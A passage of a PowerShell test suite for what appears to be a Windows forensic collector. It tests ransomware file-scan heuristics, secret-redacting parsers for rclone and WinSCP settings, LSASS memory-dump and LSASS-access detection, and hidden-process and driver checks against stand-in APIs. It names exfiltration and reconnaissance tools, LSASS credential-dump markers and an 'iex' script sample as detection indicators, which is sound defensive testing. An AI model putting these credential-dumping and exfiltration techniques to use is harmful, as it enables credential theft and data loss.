    events = @([ordered]@{ ts = '2026-05-02T09:30:00Z'; event_id = 4624; record_id = 5 }); registry = @(); processes = @()
    network = @(); users = @(); services = @(); programs = @(); prefetch = @(); shimcache = @(); filesystem = @()
    browser = @(); wmi = @(); tasks = @(); sysmon = @(); coverage = [ordered]@{ events = @() }
    extra = @{ channel_counts = @{} }; warnings = @()
    raw_logs = @(
      [ordered]@{ channel = 'Security'; file = 'Security.evtx'; size = 64; source_sha256 = $sha; exported_at = 'now'; error = '' },
      [ordered]@{ channel = 'Windows PowerShell'; file = 'Windows PowerShell.evtx'; size = 0; source_sha256 = ''; exported_at = ''; error = 'access denied' })
    raw_stage = (Join-Path $dir 'evtx')
  }
  $collection = [ordered]@{ method = 'local'; workstation = 'WS01'; account = 'x'; started_at = 'a'; finished_at = ''; parameters = [ordered]@{ days = 7 } }
  $rawInfo = Get-LocalRawLogs $res $dir
  $zip = Write-Package $res $dir ([ordered]@{ method = 'none' }) $collection $rawInfo 6>$null 3>$null
  $m = Get-Content -Raw (Join-Path $dir 'manifest.json') | ConvertFrom-Json
  $names = @($m.files | ForEach-Object { $_.name })
  $ok = ((Split-Path $dir -Leaf) -like 'IR-TEST_WS_01_*') -and (Test-Path -LiteralPath $zip) -and
        ($names -contains 'evtx/Security.evtx') -and ($names -notcontains 'evtx/Windows PowerShell.evtx') -and
        (@($m.raw_logs).Count -eq 2) -and ((@($m.raw_logs) | Where-Object { $_.channel -eq 'Security' }).match -eq $true) -and
        ((@($m.raw_logs) | Where-Object { $_.channel -eq 'Windows PowerShell' }).error -eq 'access denied') -and
        ($m.raw_logs_staging.mode -eq 'package') -and ($m.collector_sha256 -eq ('A' * 64)) -and ($m.collection.parameters.days -eq 7)
  Remove-Item -LiteralPath $OutputPath -Recurse -Force -ErrorAction SilentlyContinue
  $ok
}

Check 'v2.9 failure states: denied, locked, absent and everything else are told apart' {
  $denied = New-Object System.UnauthorizedAccessException 'Access to the path is denied.'
  $locked = New-Object System.IO.IOException('in use', -2147024864)
  $gone = New-Object System.IO.FileNotFoundException 'no such file'
  $wrapped = New-Object System.Exception('outer', $denied)
  $win32 = New-Object System.ComponentModel.Win32Exception 5
  ((Get-FailureState $denied) -eq 'denied') -and ((Get-FailureState $locked) -eq 'locked') -and
  ((Get-FailureState $gone) -eq 'absent') -and ((Get-FailureState $wrapped) -eq 'denied') -and
  ((Get-FailureState $win32) -eq 'denied') -and ((Get-FailureState (New-Object System.Exception 'other')) -eq 'failed')
}

Check 'v2.9 a listing with refusals is partial or denied, never read' {
  $sources = New-Object System.Collections.ArrayList
  $refusal = New-Object System.Management.Automation.ErrorRecord((New-Object System.UnauthorizedAccessException 'denied here'), 'x', 'PermissionDenied', $null)
  Add-ListSource 'a' 'loc' 3 @()
  Add-ListSource 'b' 'loc' 3 @($refusal)
  Add-ListSource 'c' 'loc' 0 @($refusal)
  ("$($sources[0].state),$($sources[1].state),$($sources[2].state)" -eq 'read,partial,denied') -and
  ($sources[1].denied_items -eq 1) -and ($sources[2].detail -like '*denied here*')
}

Check 'v2.9 retrieval pointers: extents and sparse runs' {
  $b = New-Object byte[] 64
  [BitConverter]::GetBytes([uint32]2).CopyTo($b, 0); [BitConverter]::GetBytes([int64]0).CopyTo($b, 8)
  [BitConverter]::GetBytes([int64]4).CopyTo($b, 16); [BitConverter]::GetBytes([int64]1000).CopyTo($b, 24)
  [BitConverter]::GetBytes([int64]6).CopyTo($b, 32); [BitConverter]::GetBytes([int64]-1).CopyTo($b, 40)
  $r = ConvertFrom-RetrievalPointers $b
  ($r.extents.Count -eq 2) -and ($r.extents[0].clusters -eq 4) -and ($r.extents[0].lcn -eq 1000) -and
  ($r.extents[1].clusters -eq 2) -and ($r.extents[1].lcn -eq -1) -and ($r.next_vcn -eq 6)
}

Check 'v2.9 a file copy: read, absent' {
  $dir = Join-Path ([System.IO.Path]::GetTempPath()) ('afa-t-' + [guid]::NewGuid().ToString('N').Substring(0, 8))
  New-Item -ItemType Directory -Path $dir | Out-Null
  $src = Join-Path $dir 'a.bin'; [System.IO.File]::WriteAllBytes($src, [byte[]](1..200))
  $ok = Copy-SourceFile $src (Join-Path $dir 'b.bin')
  $no = Copy-SourceFile (Join-Path $dir 'none.bin') (Join-Path $dir 'c.bin')
  $r = ($ok.state -eq 'read') -and ($ok.method -eq 'file read') -and ($no.state -eq 'absent') -and
       ((Get-FileHash (Join-Path $dir 'b.bin')).Hash -eq (Get-FileHash $src).Hash) -and -not (Test-Path (Join-Path $dir 'c.bin'))
  Remove-Item -LiteralPath $dir -Recurse -Force
  $r
}

Check 'v2.9 an earlier run of this exact code is skipped, anything else is read' {
  $t = @($EventTargets | Where-Object { $_.Id -eq 4104 })[0]
  $SelfText = 'function One { 1 }; function Two { "the collector itself, line two" }; more code follows here'
  function Blk([string]$text) { New-MockEvent 4104 ([ordered]@{ MessageNumber = '1'; MessageTotal = '1'; ScriptBlockText = $text }) -ProcessId 9 }
  ((Get-SkipReason $t (Blk 'function Two { "the collector itself, line two" }')) -eq 'self') -and
  ((Get-SkipReason $t (Blk 'function Two { "the collector itself, line two" } ; iex $x')) -eq '') -and
  ((Get-SkipReason $t (Blk 'more code')) -eq '')
}

foreach ($x in @('pass', 'access_key_id', 'secret_access_key', 'bearer_token', 'key_pem')) { $KnownSecretKeys[$x] = $true }
foreach ($x in @('bak', 'lnk', 'gz')) { $OrdinarySecond[$x] = $true }

Check 'v2.9 file scan: appended extensions, notes, archives, tools, and a time budget' {
  $dir = Join-Path ([System.IO.Path]::GetTempPath()) ('afa-s-' + [guid]::NewGuid().ToString('N').Substring(0, 8))
  foreach ($i in 1..25) { [System.IO.File]::WriteAllText((Join-Path (New-Item -ItemType Directory -Force -Path (Join-Path $dir "more$($i % 6)")) "m$i.pdf.xyz1"), 'x') }
  foreach ($i in 1..6) {
    $d = New-Item -ItemType Directory -Force -Path (Join-Path $dir "share$i")
    foreach ($j in 1..15) { [System.IO.File]::WriteAllText((Join-Path $d "report$j.docx.xyz1"), 'x') }
    [System.IO.File]::WriteAllText((Join-Path $d 'HOW_TO.txt'), 'read this note')
    [System.IO.File]::WriteAllText((Join-Path $d 'plan.docx.bak'), 'x')
  }
  [System.IO.File]::WriteAllText((Join-Path $dir 'rclone.exe'), 'not a program')
  $big = [System.IO.File]::Create((Join-Path $dir 'finance.7z')); $big.SetLength(11MB); $big.Dispose()
  $skipped = New-Item -ItemType Directory -Force -Path (Join-Path $dir 'skipme'); [System.IO.File]::WriteAllText((Join-Path $skipped 'adfind.exe'), 'x')
  $r = Read-FileScan @($dir) 60 $ToolNames @("$skipped")
  $none = Read-FileScan @($dir) 0 $ToolNames @()
  Remove-Item -LiteralPath $dir -Recurse -Force
  $a = @($r.appended_extensions)
  $ok = $r.complete -and ($a.Count -eq 1) -and ($a[0].extension -eq 'xyz1') -and ($a[0].count -eq 115) -and ($a[0].folders -eq 12) -and
    ((@($a[0].minutes) | ForEach-Object { $_.count } | Measure-Object -Sum).Sum -eq 115) -and
    (@($r.repeated_files)[0].name -eq 'HOW_TO.txt') -and (@($r.repeated_files)[0].folders -eq 6) -and (@($r.repeated_files)[0].text -eq 'read this note') -and
    (@($r.archives).Count -eq 1) -and (@($r.named).Count -eq 1) -and (@($r.named)[0].sha256.Length -eq 64) -and
    (-not $none.complete) -and ($none.files -eq 0)
  if ($ok) { $true } else { ConvertTo-Json $r -Depth 6 -Compress }
}

Check 'v2.9 rclone settings: where it was pointed, never a secret' {
  $c = ConvertFrom-RcloneConfig @('[mega]', 'type = mega', 'user = someone@example.test', 'pass = OBSCUREDSECRET1', '',
    '[s3]', 'type = s3', 'provider = Other', 'access_key_id = AKSECRET2', 'Secret_Access_Key = SECRET3', 'endpoint = https://u:SECRET4@s3.example.test/x?sig=SECRET5',
    '[w]', 'type = webdav', 'url = https://h.example.test/share/SECRET6#SECRET7', 'bearer_token = SECRET8',
    '[f]', 'type = ftp', 'host = user:SECRET9@ftp.example.test', 'user = ops:SECRET10',
    '[c]', 'type = crypt', 'remote = :sftp,host=h,user=u,pass=SECRET11:bucket', 'key_pem = -----BEGIN', 'SECRET12miieabcd==', 'SECRET13x = y',
    '[a:SECRET17@h]', 'type = ftp', '[nc]', 'type = webdav', 'user = tok', '[k]', 'type = s3', 'user = AKIASECRET1EXAMPLE7',
    '[c2]', 'type = crypt', 'remote = mega:SECRET14/dir', '[u]', 'type = webdav', 'url = https://user:SECRET15/b@h.example.test', '[v]', 'url = https://user:a@SECRET16@h.example.test')
  $j = ConvertTo-Json @($c.remotes) -Depth 6
  $by = @{}; foreach ($r in $c.remotes) { $by[$r.name] = $r }
  $e = ConvertFrom-RcloneConfig @('# Encrypted rclone configuration File', '', 'RCLONE_ENCRYPT_V0:', 'SECRETBLOB')
  $ok = ($j -notmatch 'SECRET\d') -and ($by.mega.settings.user -eq 'someone@example.test') -and ($by.mega.secrets_present -contains 'pass') -and
    ($by.s3.settings.endpoint -eq 's3.example.test') -and ($by.s3.secrets_present.Count -eq 2) -and ($by.w.settings.url -eq 'h.example.test') -and
    ($by.f.settings.host -eq 'ftp.example.test') -and ($by.f.settings.user -eq '') -and ($by.c.settings.remote -eq ':sftp') -and ($by.c2.settings.remote -eq 'mega:') -and
    ($by.c.secrets_present -contains 'another setting') -and ($by.u.settings.url -eq '') -and ($by.v.settings.url -eq 'h.example.test') -and
    (-not $by.nc.settings.Contains('user')) -and ($by.k.settings.user -eq '') -and
    $e.encrypted -and (@($e.remotes).Count -eq 0)
  if ($ok) { $true } else { $j }
}

Check 'v2.9 names and accounts: plain ones kept, key-like ones dropped' {
  ((Get-SafeName 'backup site') -eq 'backup site') -and ((Get-SafeName 'ops@203.0.113.9') -eq 'ops@203.0.113.9') -and ((Get-SafeName 'ops:pw@h') -like '(a name*') -and
  ((Get-SafeSetting 'user' 'CORP\svc_backup') -eq 'CORP\svc_backup') -and ((Get-SafeSetting 'user' 'someone@example.test') -eq 'someone@example.test') -and
  ((Get-SafeSetting 'user' 'drop01') -eq 'drop01') -and ((Get-SafeSetting 'user' 'Xy7TokenSecret9Q') -eq '') -and ((Get-SafeSetting 'user' 'AKIAIOSFODNN7EXAMPLE') -eq '')
}

Check 'v2.9 WinSCP settings and logs carry no secret' {
  $s = @(ConvertFrom-WinScpIni @('[Configuration\Interface]', 'Password=SECRET0', '[Sessions\backup%20site]', 'HostName=ops:SECRET1@203.0.113.9', 'UserName=ops', 'Password=A35C41SECRET2',
    'ProxyPasswordEnc=SECRET3', 'PortNumber=22', 'RemoteDirectory=/SECRET4'))
  $f = Join-Path ([System.IO.Path]::GetTempPath()) ('afa-l-' + [guid]::NewGuid().ToString('N') + '.log')
  [System.IO.File]::WriteAllLines($f, [string[]]@('2026/05/02 10:00:01 INFO : Transferred: 1.5 GiB / 4 GiB, 37%, sid=SECRET5', 'noise', 'Transferred: 4 GiB / 4 GiB, 100%, Authorization: Bearer SECRET6',
    'Transfer (UPLOAD) https://mega.example.test/folder/abc#SECRET7'))
  $l = Read-LogCounts $f 'Transferred:\s+[\d.]' 'Transferred:\s+[\d.]+\s?[KMGTPE]?i?B?(?:ytes)?\s*/\s*[\d.]+\s?[KMGTPE]?i?B?(?:ytes)?,\s*\d{1,3}%'
  $m = Read-LogCounts $f 'Transfer\s\(UPLOAD\)|upload\squeue'
  Remove-Item -LiteralPath $f -Force
  $j = (ConvertTo-Json $s -Depth 6) + ($l.lines -join '|') + ($m.lines -join '|')
  $ok = ($j -cnotmatch 'SECRET\d') -and ($s.Count -eq 1) -and ($s[0].name -eq 'backup site') -and ($s[0].settings.host -eq '203.0.113.9') -and
    ($s[0].secrets_present.Count -eq 2) -and ($l.count -eq 2) -and ($l.lines[0] -eq '2026/05/02 10:00:01 Transferred: 1.5 GiB / 4 GiB, 37%') -and ($m.count -eq 1) -and ($m.lines.Count -eq 0)
  if ($ok) { $true } else { $j }
}

# The locked-file path needs Windows and elevation: a file another handle holds exclusively
# is read from the volume and must come back byte for byte; a file whose access is refused
# must be recorded as denied and never read another way.
$elevated = $false
try { $elevated = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltinRole]::Administrator) } catch { }
# v2.15: memory dumps by their first bytes, and who opened LSASS
# a minidump as minidumpapiset.h describes it: a header, one stream (the module list) and its names. No memory is in it.
function New-Minidump([string[]]$names, [string]$mark = 'MDMP') {
  $m = New-Object System.IO.MemoryStream; $w = New-Object System.IO.BinaryWriter($m)
  $w.Write([System.Text.Encoding]::ASCII.GetBytes($mark)); foreach ($v in 0xA793, 1, 32, 0, 1777712400, 0, 0) { $w.Write([uint32]$v) }
  foreach ($v in 4, (4 + 108 * $names.Count), 44) { $w.Write([uint32]$v) }; $w.Write([uint32]$names.Count)
  $at = 48 + 108 * $names.Count
  foreach ($n in $names) { $row = New-Object byte[] 108; [BitConverter]::GetBytes([uint32]$at).CopyTo($row, 20); $w.Write($row); $at += 4 + 2 * $n.Length + 2 }
  foreach ($n in $names) { $w.Write([uint32](2 * $n.Length)); $w.Write([System.Text.Encoding]::Unicode.GetBytes($n)); $w.Write([uint16]0) }
  return ,$m.ToArray()
}
Check 'v2.15 a dump is known by its first bytes, and LSASS by its list of modules' {
  $dir = [System.IO.Path]::Combine([System.IO.Path]::GetTempPath(), 'afa-dump-' + [guid]::NewGuid().ToString('N')); [void][System.IO.Directory]::CreateDirectory($dir)
  $save = { param($n, $b, $size) $p = [System.IO.Path]::Combine($dir, $n); [System.IO.File]::WriteAllBytes($p, $b); if ($size) { $f = [System.IO.File]::OpenWrite($p); $f.SetLength($size); $f.Dispose() } }
  & $save 'report.docx' (New-Minidump @('C:\Windows\System32\lsass.exe', 'C:\Windows\System32\lsasrv.dll')) 2MB
  & $save 'app.dmp' (New-Minidump @('C:\Tools\harmless.exe', 'C:\Windows\System32\ntdll.dll')) 0
  & $save 'lsass-notes.txt' ([System.Text.Encoding]::ASCII.GetBytes('these are only notes about lsass, no dump of it at all')) 0
  & $save 'MEMORY.DMP' ([System.Text.Encoding]::ASCII.GetBytes('PAGEDU64' + ('x' * 100))) 0
  & $save 'big.bin' (New-Object byte[] 100) 2MB
  & $save 'odd.dmp' (New-Minidump @('C:\Users\Public\lsass.exe')) 0
  $cut = New-Minidump @('C:\Windows\System32\lsass.exe'); & $save 'cut.dmp' ([byte[]]$cut[0..90]) 0
  $wild = New-Minidump @('x'); [BitConverter]::GetBytes([uint32]4294967295).CopyTo($wild, 44); & $save 'wild.dmp' $wild 0
  $r = (Read-FileScan @($dir) 60 $ToolNames @()).dumps; $none = Find-MemoryDumps @(@{ path = "$dir/app.dmp"; size = 1; created = ''; modified = ''; attributes = 4096 }) 9; $late = Find-MemoryDumps @(@{ path = "$dir/app.dmp"; size = 1; created = ''; modified = ''; attributes = 0 }) 0
  [System.IO.Directory]::Delete($dir, $true)
  $by = @{}; foreach ($d in $r.found) { $by[($d.path -split '[\\/]')[-1]] = $d }
  if ($r.opened -eq 8 -and $by.Count -eq 6 -and $by['odd.dmp'].lsass -eq $false -and $by['report.docx'].lsass -eq $true -and $by['report.docx'].first_module -like '*lsass.exe' -and $by['report.docx'].modules -eq 2 -and $by['report.docx'].written -like '2026-05-02T*' -and
      $by['report.docx'].sha256.Length -eq 64 -and $by['app.dmp'].lsass -eq $false -and $by['app.dmp'].first_module -like '*harmless.exe' -and $by['MEMORY.DMP'].kind -eq 'system memory' -and $null -eq $by['cut.dmp'].lsass -and
      $null -eq $by['wild.dmp'].lsass -and $none.kept_elsewhere -eq 1 -and $none.opened -eq 0 -and $late.not_reached -eq 1) { $true } else { (ConvertTo-Json $r -Depth 5 -Compress) + (ConvertTo-Json $none -Compress) + (ConvertTo-Json $late -Compress) }
}
Check 'v2.15 4656 and 4663: only LSASS is kept, with who, which rights and whether it was refused' {
  $d = [ordered]@{ SubjectUserSid = 'S-1-5-21-9'; SubjectUserName = 'jdoe'; SubjectDomainName = 'CORP'; SubjectLogonId = '0x1a2b'; ObjectServer = 'Security'; ObjectType = 'Process'
    ObjectName = '\Device\HarddiskVolume3\Windows\System32\lsass.exe'; HandleId = '0x1'; AccessMask = '0x1010'; ProcessId = '0x10'; ProcessName = 'C:\Users\Public\x.exe' }
  $e = New-MockEvent 4656 $d; $e | Add-Member -MemberType NoteProperty -Name Keywords -Value ([int64]0x8010000000000000)
  $t = @($EventTargets | Where-Object { $_.Id -eq 4656 })[0]; $r = ConvertTo-AfaEvent $e 'Security'; $keep = Get-SkipReason $t $e
  $d.ObjectName = '\Device\HarddiskVolume3\Windows\explorer.exe'; $other = Get-SkipReason $t (New-MockEvent 4656 $d)
  $d.ObjectName = 'C:\Windows\System32\lsass.exe'; $d.ProcessId = '0x{0:x}' -f $PID; $self = Get-SkipReason $t (New-MockEvent 4663 $d)
  $e | Add-Member -Force -MemberType NoteProperty -Name Keywords -Value ([int64]-9214364837600034816); $ok = ConvertTo-AfaEvent $e 'Security'
  if ($r.process -eq 'x.exe' -and $r.user -eq 'jdoe' -and $r.properties -eq 'AccessMask=0x1010; Program=C:\Users\Public\x.exe' -and $r.status -eq 'refused' -and $ok.status -eq 'granted' -and $keep -eq '' -and $other -eq 'other' -and $self -eq 'self') { $true } else { "$keep|$other|$self|$($ok.status)|" + (ConvertTo-Json $r -Compress) }
}
Check 'v2.15 Defender, crash, Code Integrity and package events' {
  $asr = ConvertTo-AfaEvent (New-MockEvent 1121 ([ordered]@{ 'Product Name' = 'x'; ID = '9E6C4E1F-7D60-472F-BA1A-A39EF669E4B2'; 'Detection Time' = 't'; User = 'CORP\jdoe'; Path = 'C:\Windows\System32\lsass.exe'; 'Process Name' = 'C:\Users\Public\x.exe' })) $DefenderLog
  $ci = ConvertTo-AfaEvent (New-MockEvent 3066 ([ordered]@{ FileNameLength = 9; FileNameBuffer = '\Device\HarddiskVolume3\Windows\System32\sso.dll'; ProcessNameLength = 9; ProcessNameBuffer = '\Device\HarddiskVolume3\Windows\System32\lsass.exe' })) $CiLog
  $crash = ConvertTo-AfaEvent (New-MockEvent 1000 ([ordered]@{ AppName = 'lsass.exe'; AppVersion = '10.0' })) 'Application'
  $pack = ConvertTo-AfaEvent (New-MockEvent 4622 ([ordered]@{ SecurityPackageName = 'C:\Windows\system32\kerberos.DLL : Kerberos' })) 'Security'
  $ppl = ConvertTo-AfaEvent (New-MockEvent 12 ([ordered]@{ Level = '4' })) 'System'
  if ($asr.target_info -like '9E6C*' -and $asr.properties -like '*Program=C:\Users\Public\x.exe*' -and $asr.detail -like '*blocked*' -and $ci.target_file -like '*sso.dll' -and $ci.process -eq 'lsass.exe' -and $crash.detail -eq 'LSASS crashed' -and
      $pack.target_info -like '*Kerberos' -and $ppl.detail -like '*protected process*') { $true } else { ConvertTo-Json @($asr, $ci, $crash, $pack, $ppl) -Compress }
}
# v2.15: lists of processes and threads asked for in more than one way, against a stand-in
Add-Type -TypeDefinition @'
using System; using System.Collections.Generic; using System.Reflection; using System.Runtime.InteropServices; using System.Text;
public static class FakeLists {
  public static HashSet<int> Alive = new HashSet<int>(), Ended = new HashSet<int>(), Refuse = new HashSet<int>(); public static Dictionary<int, int> Threads = new Dictionary<int, int>();
  public static List<uint> Asked = new List<uint>(); public static int Open = 0; static Dictionary<long, int> h = new Dictionary<long, int>(); static long next = 0x100;
  [DllImport("kernel32.dll", EntryPoint = "SetLastError", SetLastError = true)] static extern void Native(uint e);
  static void Fail(int code) { MethodInfo m = typeof(Marshal).GetMethod("SetLastPInvokeError"); if (m != null) m.Invoke(null, new object[] { code }); else Native((uint)code); }
  static IntPtr Give(int id) { next += 4; h[next] = id; Open++; return new IntPtr(next); }
  public static IntPtr OpenProcess(uint a, bool i, int id) { Asked.Add(a); if (Refuse.Contains(id)) { Fail(5); return IntPtr.Zero; } if (Alive.Contains(id) || Ended.Contains(id)) return Give(id); Fail(87); return IntPtr.Zero; }
  public static IntPtr OpenThread(uint a, bool i, int id) { Asked.Add(a); if (Threads.ContainsKey(id)) return Give(id); Fail(87); return IntPtr.Zero; }
  public static bool CloseHandle(IntPtr p) { Open--; return h.Remove(p.ToInt64()); }
  public static bool GetExitCodeProcess(IntPtr p, ref int x) { x = Ended.Contains(h[p.ToInt64()]) ? 0 : 259; return true; }
  public static bool GetExitCodeThread(IntPtr p, ref int x) { x = 259; return true; }
  public static HashSet<int> Late = new HashSet<int>();                       // ended with the exit code 259
  static bool Times(IntPtr p, ref long a, ref long b) { a = 100; b = Late.Contains(h[p.ToInt64()]) ? 200 : 0; return true; }
  public static bool GetProcessTimes(IntPtr p, ref long a, ref long b, ref long c, ref long d) { return Times(p, ref a, ref b); }
  public static bool GetThreadTimes(IntPtr p, ref long a, ref long b, ref long c, ref long d) { return Times(p, ref a, ref b); }
  public static int GetProcessIdOfThread(IntPtr p) { return Threads[h[p.ToInt64()]]; }
  public static bool QueryFullProcessImageNameW(IntPtr p, uint f, byte[] b, ref int n) { string s = "C:\\Users\\Public\\hidden.exe"; Encoding.Unicode.GetBytes(s).CopyTo(b, 0); n = s.Length; return true; }
  public static bool EnumDeviceDrivers(long[] a, uint cb, ref uint need) { a[0] = 0x1000; a[1] = 0x2000; a[2] = 0; need = 24; return true; }
  public static uint GetDeviceDriverFileNameW(IntPtr p, byte[] b, uint n) { string s = p.ToInt64() == 0x1000 ? "\\SystemRoot\\System32\\drivers\\a.sys" : "\\??\\C:\\Temp\\evil.sys"; Encoding.Unicode.GetBytes(s).CopyTo(b, 0); return (uint)s.Length; }
}
'@
Check 'v2.15 a process or thread that the lists leave out is found, and one that came or went is not' {
  foreach ($i in 100, 104, 200, 300) { [void][FakeLists]::Alive.Add($i) }; [void][FakeLists]::Ended.Add(400); [void][FakeLists]::Refuse.Add(500); foreach ($t in 108, 600, 604, 608, 612, 616) { [FakeLists]::Threads[$t] = 100 }; [FakeLists]::Threads[616] = 104
  [void][FakeLists]::Alive.Add(320); [void][FakeLists]::Late.Add(320); [void][FakeLists]::Late.Add(608)      # both ended, with a code that looks like "still running"
  $script:n = 0
  $lists = { $script:n++; @{ processes = $(if ($script:n -eq 1) { @{ 0 = 'Idle'; 4 = 'System'; 100 = 'a'; 104 = 'b' } } else { @{ 0 = 'Idle'; 4 = 'System'; 100 = 'a'; 104 = 'b'; 200 = 'new' } }); threads = $(if ($script:n -eq 1) { @{ 108 = 100 } } elseif ($script:n -eq 2) { @{ 108 = 100; 604 = 100 } } else { @{ 108 = 100; 604 = 100; 612 = 100 } }); no_threads = @{ 104 = $true } } }
  $r = Compare-ProcessLists ([FakeLists]) $lists @(4, 100) { @(4, 100, 999) } 60
  $late = Compare-ProcessLists ([FakeLists]) $lists @(4, 100, 104) { $null } -1
  $dumb = Compare-ProcessLists ([FakeLists]) $lists @(4) { $null } 60; $none = Compare-ProcessLists ([FakeLists]) $lists $null { throw 'never asked' } 60
  if ($r.complete -and ($r.processes | ForEach-Object { $_.pid }) -join ',' -eq '300,500' -and $r.processes[0].path -like '*hidden.exe' -and $r.processes[1].refused -and @($r.threads).Count -eq 1 -and $r.threads[0].tid -eq 600 -and $r.threads[0].process -eq 'a' -and
      @($r.not_in_wmi).Count -eq 1 -and $r.not_in_wmi[0].pid -eq 104 -and [FakeLists]::Open -eq 0 -and (@([FakeLists]::Asked | Sort-Object -Unique) -join ',') -eq '2048,4096' -and -not $late.complete -and -not @($late.not_in_wmi).Count -and
      $r.control_asked -eq 3 -and $r.control_answered -eq 3 -and $r.wmi_compared -and $r.threads_not_listed_for -eq 1 -and -not $dumb.wmi_compared -and -not @($dumb.not_in_wmi).Count -and -not $none.wmi_compared -and -not @($none.not_in_wmi).Count) { $true } else { (ConvertTo-Json $r -Depth 4 -Compress) + [FakeLists]::Open + (ConvertTo-Json $late -Compress) }
}
Check 'v2.15 loaded drivers with their files, and one without an address' {
  $env:WINDIR = 'C:\Windows'; $d = Get-LoadedDrivers ([FakeLists])
  if ($d.Count -eq 3 -and $d[0].path -eq 'C:\Windows\System32\drivers\a.sys' -and $d[1].path -eq 'C:\Temp\evil.sys' -and $d[1].on_disk -eq $false -and $d[2].base -eq '0x0' -and $d[2].path -eq '' -and $null -eq $d[2].on_disk -and
      (ConvertFrom-DriverPath 'x.sys') -eq 'C:\Windows\System32\drivers\x.sys' -and (ConvertFrom-DriverPath '\Device\HarddiskVolume3\x.sys') -eq '' -and (ConvertFrom-DriverPath '\\?\C:\a\x.sys') -eq 'C:\a\x.sys' -and
      (ConvertFrom-DriverPath '\??\Volume{1}\x.sys') -eq '\\?\Volume{1}\x.sys') { $true } else { ConvertTo-Json $d -Compress }
}
if ([System.Environment]::OSVersion.Platform -eq 'Win32NT') {
  Check 'v2.15 on real Windows the lists agree, and drivers have their files' {
    $api = Get-NativeListApi; try { [System.Diagnostics.Process]::EnterDebugMode() } catch { }
    $r = Compare-ProcessLists $api { Get-SystemLists } @(Get-CimInstance Win32_Process | ForEach-Object { $_.ProcessId }) { @(Get-CimInstance Win32_Process | ForEach-Object { $_.ProcessId }) } 60
    $d = Get-LoadedDrivers $api; $there = @($d | Where-Object { $_.on_disk }).Count
    Write-Output "   $(ConvertTo-Json $r -Depth 4 -Compress); $($d.Count) drivers, $there on disk; not: $(@($d | Where-Object { -not $_.on_disk } | ForEach-Object { $_.raw }) -join ', ')" | Out-Host
    if ($r.complete -and $r.control_answered -gt 0.9 * $r.control_asked -and $r.wmi_compared -and -not @($r.not_in_wmi).Count -and $r.processes_listed -gt 20 -and -not @($r.processes).Count -and -not @($r.threads).Count -and $d.Count -gt 50 -and $there -gt 0.9 * $d.Count) { $true } else { 'see the line above' }
  }
}
# v2.14: the change journal through a stand-in for the volume queries
Add-Type -TypeDefinition @'
using System; using System.Collections.Generic; using System.Reflection; using System.Runtime.InteropServices; using System.Text;
public static class FakeVolume {
  public static byte[] Journal = new byte[0]; public static long First = 0; public static List<byte[]> Files = new List<byte[]>(); public static int Off = 0, Overtake = 0, Batch = 4096; public static List<string> Asked = new List<string>();
  [DllImport("kernel32.dll", EntryPoint = "SetLastError", SetLastError = true)] static extern void Native(uint e);
  static bool Fail(int code) { MethodInfo m = typeof(Marshal).GetMethod("SetLastPInvokeError"); if (m != null) m.Invoke(null, new object[] { code }); else Native((uint)code); return false; }
  public static byte[] Record(ulong file, ulong parent, long usn, uint reason, uint attributes, string name) {
    byte[] t = Encoding.Unicode.GetBytes(name); int n = (60 + t.Length + 7) & ~7; byte[] b = new byte[n];
    BitConverter.GetBytes(n).CopyTo(b, 0); b[4] = 2; BitConverter.GetBytes(file).CopyTo(b, 8); BitConverter.GetBytes(parent).CopyTo(b, 16); BitConverter.GetBytes(usn).CopyTo(b, 24);
    BitConverter.GetBytes(new DateTime(2026, 5, 2, 10, 0, 0, DateTimeKind.Utc).ToFileTimeUtc() + usn).CopyTo(b, 32); BitConverter.GetBytes(reason).CopyTo(b, 40); BitConverter.GetBytes(attributes).CopyTo(b, 52);
    BitConverter.GetBytes((ushort)t.Length).CopyTo(b, 56); b[58] = 60; t.CopyTo(b, 60); return b;
  }
  // records one after another, never across a page
  public static void Fill(int count) {
    List<byte> all = new List<byte>();
    for (int i = 0; i < count; i++) {
      string name = "file" + i + ".docx"; int n = Record(1, 1, 0, 0, 0, name).Length;
      if (all.Count % 4096 + n > 4096) while (all.Count % 4096 != 0) all.Add(0);
      all.AddRange(Record((ulong)(1000 + i), 0x0001000000000028, all.Count, 0x100, 0x20, name));
    }
    Journal = all.ToArray();
  }
  public static bool DeviceIoControl(object volume, uint control, byte[] input, uint inLength, byte[] output, uint outLength, ref uint got, IntPtr overlapped) {
    Asked.Add("0x" + control.ToString("x8")); got = 0;
    if (Off != 0) return Fail(Off);
    if (control == 0x000900F4) {
      BitConverter.GetBytes((ulong)77).CopyTo(output, 0); BitConverter.GetBytes(First).CopyTo(output, 8); BitConverter.GetBytes((long)Journal.Length).CopyTo(output, 16); BitConverter.GetBytes(33554432L).CopyTo(output, 40); got = 56; return true;
    }
    if (control == 0x000900BB) {
      if (Overtake > 0) { First = Overtake; Overtake = 0; }
      long at = BitConverter.ToInt64(input, 0);
      if (BitConverter.ToUInt64(input, 32) != 77 || BitConverter.ToUInt32(input, 8) != 0xFFFFFFFF) return Fail(87);
      if (at < First) return Fail(1181);
      int o = 8;
      while (at < Journal.Length && o < Batch) { int n = BitConverter.ToInt32(Journal, (int)at); if (n == 0) { at = (at / 4096 + 1) * 4096; continue; } Array.Copy(Journal, at, output, o, n); o += n; at += n; }
      BitConverter.GetBytes(at).CopyTo(output, 0); got = (uint)o; return true;
    }
    if (control == 0x000900B3) {
      int i = (int)BitConverter.ToInt64(input, 0); if (i >= Files.Count) return Fail(38);
      int o = 8; for (int k = 0; k < 3 && i < Files.Count; k++, i++) { Files[i].CopyTo(output, o); o += Files[i].Length; }
      BitConverter.GetBytes((long)i).CopyTo(output, 0); got = (uint)o; return true;
    }
    return Fail(1);
  }
}
'@
function Get-Journal([int64]$cap = 1GB, [double]$limit = 1e9) {
  $to = New-Object System.IO.MemoryStream; $r = Read-ChangeJournal ([FakeVolume]) $null $to $cap ([System.Diagnostics.Stopwatch]::StartNew()) $limit
  $r.data = $to.ToArray(); return $r
}
[FakeVolume]::Fill(500)
Check 'v2.14 the whole journal is read, batch after batch, as Windows gives it' {
  $r = Get-Journal; $n = 0; $at = 0; while ($at -lt $r.data.Length) { $n++; $at += [BitConverter]::ToInt32($r.data, $at) }
  if ($n -eq 500 -and $r.complete -and $r.start -eq 0 -and $r.reached -eq $r.next -and $r.bytes -eq $r.data.Length -and $r.id -eq '000000000000004d') { $true } else { "$n records, $($r.complete), $($r.reached) of $($r.next)" }
}
Check 'v2.14 over the cap, the newest records from a page border' {
  $r = Get-Journal 10000
